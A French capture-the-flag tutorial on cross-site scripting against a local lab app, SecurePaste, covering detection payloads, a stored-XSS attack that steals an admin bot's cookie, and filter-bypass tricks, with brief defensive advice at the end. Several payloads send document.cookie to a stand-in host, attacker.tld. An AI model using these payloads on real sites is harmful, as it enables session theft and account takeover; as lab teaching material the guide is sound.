# Cross-Site Scripting (XSS)

Challenge cible : **http://localhost:5002/** (SecurePaste). `/paste/<id>` affiche le contenu brut, `/search?q=` réfléchit `q`, un bot admin relit les pastes signalés.

## Comment ça marche

Le navigateur de la victime exécute n'importe quel JavaScript présent dans le HTML de la page, **si le site l'y a mis sans l'échapper**. Trois familles :

- **Réfléchi** : le payload vient de l'URL/requête et ressort immédiatement dans la réponse (`/search?q=<script>...`).
- **Stocké** : le payload est sauvegardé côté serveur (un paste, un commentaire) et s'exécute pour chaque visiteur de la page, y compris un admin.
- **DOM-based** : le payload n'atteint jamais le serveur, il est injecté via du JS côté client (`innerHTML`, `location.hash`...).

## 1. Identifier / confirmer

```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><script>alert(1)</script>
```

Teste sur `/search?q=` :

```bash
curl -s "http://localhost:5002/search?q=<script>alert(1)</script>" | grep -i script
```

Si le payload ressort tel quel (non échappé en `&lt;script&gt;`) → vulnérable.

## 2. XSS réfléchi — payload direct

```
http://localhost:5002/search?q=<script>alert(document.domain)</script>
```

Utile pour un phishing ciblé (lien envoyé à une victime), mais ici pas de victime réelle : sert surtout à prouver la vulnérabilité.

## 3. XSS stocké — voler le cookie de l'admin (le vrai objectif ici)

1. Crée un paste avec ce contenu :

```html
<script>fetch('/collect?c='+encodeURIComponent(document.cookie))</script>
```

2. Note l'id du paste renvoyé, puis signale-le à l'admin (bouton "Signaler" après création, ou directement) :

```bash
curl -s http://localhost:5002/paste -d "title=test" -d "content=<script>fetch('/collect?c='+encodeURIComponent(document.cookie))</script>" 
curl -s http://localhost:5002/report -d "paste_id=<ID_DU_PASTE>"
```

3. Le bot admin (service séparé, vrai navigateur) visite le paste dans les secondes qui suivent, exécute le script, et envoie son cookie à `/collect` (qui fait ici office de "serveur attaquant" — en situation réelle tu utiliserais ton propre serveur, par ex. `python3 -m http.server`, ou un service comme webhook.site).

4. Regarde le résultat :

```bash
curl -s http://localhost:5002/leaks
```

Le flag est dans la valeur du cookie exfiltré.

## 4. Payloads utiles en pratique

```html
<script>fetch('http://attacker.tld/x?c='+document.cookie)</script>
<img src="x" onerror="fetch('/collect?c='+document.cookie)">
<script>new Image().src='/collect?c='+document.cookie</script>
<script>document.location='http://attacker.tld/?c='+document.cookie</script>
```

## 5. Contournement de filtres simples

```html
<ScRiPt>alert(1)</sCrIpT>              <!-- casse mélangée -->
<svg/onload=alert(1)>                  <!-- sans espace -->
<img src=x onerror=alert`1`>           <!-- backticks au lieu de parenthèses -->
<body onload=alert(1)>
javascript:alert(1)                    <!-- dans un attribut href -->
```

## 6. Outils

```bash
# XSStrike (scanner XSS automatique)
xsstrike -u "http://localhost:5002/search?q=test"

# Vérifier rapidement si un payload passe à travers plusieurs encodages
python3 -c "import urllib.parse; print(urllib.parse.quote('<script>alert(1)</script>'))"
```

## À retenir pour se défendre

- Échapper systématiquement à l'affichage (`{{ content }}` sans `| safe` dans Jinja2, auto-escape activé).
- `Content-Security-Policy` restrictive (`script-src 'self'`).
- Cookies de session en `HttpOnly` (inaccessibles à `document.cookie`) + `SameSite`.
